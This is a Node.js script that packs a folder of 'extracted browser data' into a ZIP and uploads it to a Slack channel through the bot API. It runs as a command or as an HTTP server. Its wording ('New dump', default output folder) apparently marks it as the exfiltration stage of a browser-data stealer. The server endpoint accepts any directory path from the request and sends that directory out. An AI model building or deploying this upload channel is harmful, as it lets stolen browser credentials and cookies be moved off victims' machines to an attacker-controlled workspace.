#!/usr/bin/env node
'use strict';

/**
 * Slack uploader for extracted browser data.
 *
 * Usage:
 *   node src/slack-bot.js --dir output
 *   node src/slack-bot.js --dir output --channel C0123456789 --message "New dump"
 *   node src/slack-bot.js --serve            (HTTP mode, POST /send-extracted-data)
 *
 * Configuration (environment or .env):
 *   SLACK_BOT_TOKEN   xoxb-...     (required)
 *   SLACK_CHANNEL_ID  C0123456789  (required)
 */

const fs = require('fs');
const path = require('path');
const zlib = require('zlib');
const axios = require('axios');

const SLACK_API = 'https://slack.com/api';

function loadEnv(file) {
  if (!fs.existsSync(file)) return;
  for (const rawLine of fs.readFileSync(file, 'utf8').split(/\r?\n/)) {
    const line = rawLine.trim();
    if (!line || line.startsWith('#')) continue;
    const eq = line.indexOf('=');
    if (eq === -1) continue;
    const key = line.slice(0, eq).trim();
    let value = line.slice(eq + 1).trim();
    if (
      (value.startsWith('"') && value.endsWith('"')) ||
      (value.startsWith("'") && value.endsWith("'"))
    ) {
      value = value.slice(1, -1);
    }
    if (!(key in process.env)) process.env[key] = value;
  }
}

loadEnv(path.join(__dirname, '..', '.env'));

function parseArgs(argv) {
  const args = { dir: null, channel: null, message: null, serve: false, port: 3000 };
  for (let i = 0; i < argv.length; i++) {
    const arg = argv[i];
    if (arg === '--dir' || arg === '-d') args.dir = argv[++i];
    else if (arg === '--channel' || arg === '-c') args.channel = argv[++i];
    else if (arg === '--message' || arg === '-m') args.message = argv[++i];
    else if (arg === '--port' || arg === '-p') args.port = Number(argv[++i]) || 3000;
    else if (arg === '--serve') args.serve = true;
    else if (arg === '--help' || arg === '-h') args.help = true;
  }
  return args;
}

function collectFiles(root) {
  const files = [];
  const walk = (current, rel) => {
    for (const entry of fs.readdirSync(current, { withFileTypes: true })) {
      const full = path.join(current, entry.name);
      const relPath = rel ? `${rel}/${entry.name}` : entry.name;
      if (entry.isDirectory()) walk(full, relPath);
      else if (entry.isFile()) files.push({ full, relPath, size: fs.statSync(full).size });
    }
  };
  walk(root, '');
  return files;
}

/** Packs a directory into an in-memory .zip buffer. */
function archiveDirectory(dir) {
  const files = collectFiles(dir);
  const chunks = [];
  const central = [];
  let offset = 0;

  const now = new Date();
  const dosTime =
    (now.getHours() << 11) | (now.getMinutes() << 5) | Math.floor(now.getSeconds() / 2);
  const dosDate =
    ((now.getFullYear() - 1980) << 9) | ((now.getMonth() + 1) << 5) | now.getDate();

  for (const file of files) {
    const data = fs.readFileSync(file.full);
    const name = Buffer.from(file.relPath, 'utf8');
    const crc = zlib.crc32 ? zlib.crc32(data) : crc32Fallback(data);

    const deflated = zlib.deflateRawSync(data, { level: 9 });
    const useDeflate = deflated.length < data.length;
    const payload = useDeflate ? deflated : data;
    const method = useDeflate ? 8 : 0;

    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0, 6);
    local.writeUInt16LE(method, 8);
    local.writeUInt16LE(dosTime, 10);
    local.writeUInt16LE(dosDate, 12);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(payload.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26);
    local.writeUInt16LE(0, 28);

    chunks.push(local, name, payload);

    const entry = Buffer.alloc(46);
    entry.writeUInt32LE(0x02014b50, 0);
    entry.writeUInt16LE(20, 4);
    entry.writeUInt16LE(20, 6);
    entry.writeUInt16LE(0, 8);
    entry.writeUInt16LE(method, 10);
    entry.writeUInt16LE(dosTime, 12);
    entry.writeUInt16LE(dosDate, 14);
    entry.writeUInt32LE(crc, 16);
    entry.writeUInt32LE(payload.length, 20);
    entry.writeUInt32LE(data.length, 24);
    entry.writeUInt16LE(name.length, 28);
    entry.writeUInt16LE(0, 30);
    entry.writeUInt16LE(0, 32);
    entry.writeUInt16LE(0, 34);
    entry.writeUInt16LE(0, 36);
    entry.writeUInt32LE(0, 38);
    entry.writeUInt32LE(offset, 42);

    central.push(entry, name);
    offset += local.length + name.length + payload.length;
  }

  const centralBuffer = Buffer.concat(central);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(files.length, 8);
  eocd.writeUInt16LE(files.length, 10);
  eocd.writeUInt32LE(centralBuffer.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...chunks, centralBuffer, eocd]);
}

/** CRC-32 for Node versions without zlib.crc32. */
function crc32Fallback(buffer) {
  let crc = 0xffffffff;
  for (let i = 0; i < buffer.length; i++) {
    crc ^= buffer[i];
    for (let k = 0; k < 8; k++) {
      crc = crc & 1 ? 0xedb88320 ^ (crc >>> 1) : crc >>> 1;
    }
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function summarize(dir) {
  const files = collectFiles(dir);
  const total = files.reduce((sum, f) => sum + f.size, 0);
  return { count: files.length, bytes: total };
}

/**
 * Uploads a buffer to a Slack channel using the external upload flow
 * (files.getUploadURLExternal -> upload_url -> files.completeUploadExternal).
 * Talks to the HTTP API directly so it works with any @slack/web-api version.
 */
async function uploadToSlack({ token, channel, filename, buffer, title, comment }) {
  const auth = { Authorization: `Bearer ${token}` };

  const urlResponse = await axios.post(
    `${SLACK_API}/files.getUploadURLExternal`,
    new URLSearchParams({ filename, length: String(buffer.length) }).toString(),
    {
      headers: { ...auth, 'Content-Type': 'application/x-www-form-urlencoded' },
      timeout: 60000,
    }
  );

  if (!urlResponse.data || !urlResponse.data.ok) {
    throw new Error(
      `files.getUploadURLExternal failed: ${(urlResponse.data && urlResponse.data.error) || 'unknown_error'}`
    );
  }

  const { upload_url: uploadUrl, file_id: fileId } = urlResponse.data;

  await axios.post(uploadUrl, buffer, {
    headers: { 'Content-Type': 'application/octet-stream' },
    maxBodyLength: Infinity,
    maxContentLength: Infinity,
    timeout: 300000,
  });

  const completeResponse = await axios.post(
    `${SLACK_API}/files.completeUploadExternal`,
    {
      files: [{ id: fileId, title: title || filename }],
      channel_id: channel,
      initial_comment: comment || undefined,
    },
    {
      headers: { ...auth, 'Content-Type': 'application/json; charset=utf-8' },
      timeout: 60000,
    }
  );

  if (!completeResponse.data || !completeResponse.data.ok) {
    throw new Error(
      `files.completeUploadExternal failed: ${(completeResponse.data && completeResponse.data.error) || 'unknown_error'}`
    );
  }

  return completeResponse.data.files ? completeResponse.data.files[0] : null;
}

async function sendExtractedData({ dir, token, channel, message }) {
  if (!token) throw new Error('SLACK_BOT_TOKEN is not set');
  if (!channel) throw new Error('SLACK_CHANNEL_ID is not set');
  if (!dir || !fs.existsSync(dir)) throw new Error(`Directory not found: ${dir}`);

  const stats = summarize(dir);
  if (stats.count === 0) throw new Error(`No files to send in ${dir}`);

  const stamp = new Date().toISOString().replace(/[:.]/g, '-');
  const filename = `extracted-data-${stamp}.zip`;
  const buffer = archiveDirectory(dir);

  const comment =
    message ||
    `Extracted browser data: ${stats.count} file(s), ${(stats.bytes / 1024).toFixed(1)} KB`;

  const file = await uploadToSlack({
    token,
    channel,
    filename,
    buffer,
    title: filename,
    comment,
  });

  return { filename, bytes: buffer.length, files: stats.count, slackFile: file };
}

function startServer({ token, channel, port }) {
  const express = require('express');
  const app = express();
  app.use(express.json({ limit: '256mb' }));

  app.get('/health', (_req, res) => res.json({ ok: true }));

  app.post('/send-extracted-data', async (req, res) => {
    try {
      const dir = (req.body && req.body.path) || path.join(__dirname, '..', 'output');
      const result = await sendExtractedData({
        dir,
        token,
        channel,
        message: req.body && req.body.message,
      });
      res.json({ ok: true, ...result });
    } catch (err) {
      res.status(500).json({ ok: false, error: err.message });
    }
  });

  app.listen(port, () => {
    console.log(`Slack uploader listening on http://localhost:${port}`);
    console.log('  POST /send-extracted-data  {"path":"output","message":"optional"}');
  });
}

async function main() {
  const args = parseArgs(process.argv.slice(2));

  if (args.help) {
    console.log(
      [
        'Usage: node src/slack-bot.js [options]',
        '',
        '  -d, --dir <path>       Directory with extracted data (default: ./output)',
        '  -c, --channel <id>     Slack channel ID (default: SLACK_CHANNEL_ID)',
        '  -m, --message <text>   Message posted with the upload',
        '      --serve            Run as an HTTP server instead of one-shot upload',
        '  -p, --port <n>         Port for --serve (default: 3000)',
      ].join('\n')
    );
    return;
  }

  const token = process.env.SLACK_BOT_TOKEN;
  const channel = args.channel || process.env.SLACK_CHANNEL_ID;

  if (args.serve) {
    startServer({ token, channel, port: args.port });
    return;
  }

  const dir = path.resolve(args.dir || path.join(__dirname, '..', 'output'));
  const result = await sendExtractedData({ dir, token, channel, message: args.message });
  console.log(
    `Uploaded ${result.filename} (${(result.bytes / 1024).toFixed(1)} KB, ${result.files} file(s)) to ${channel}`
  );
}

if (require.main === module) {
  main().catch((err) => {
    console.error(`[-] ${err.message}`);
    process.exit(1);
  });
}

module.exports = { sendExtractedData, uploadToSlack, archiveDirectory, crc32Fallback };
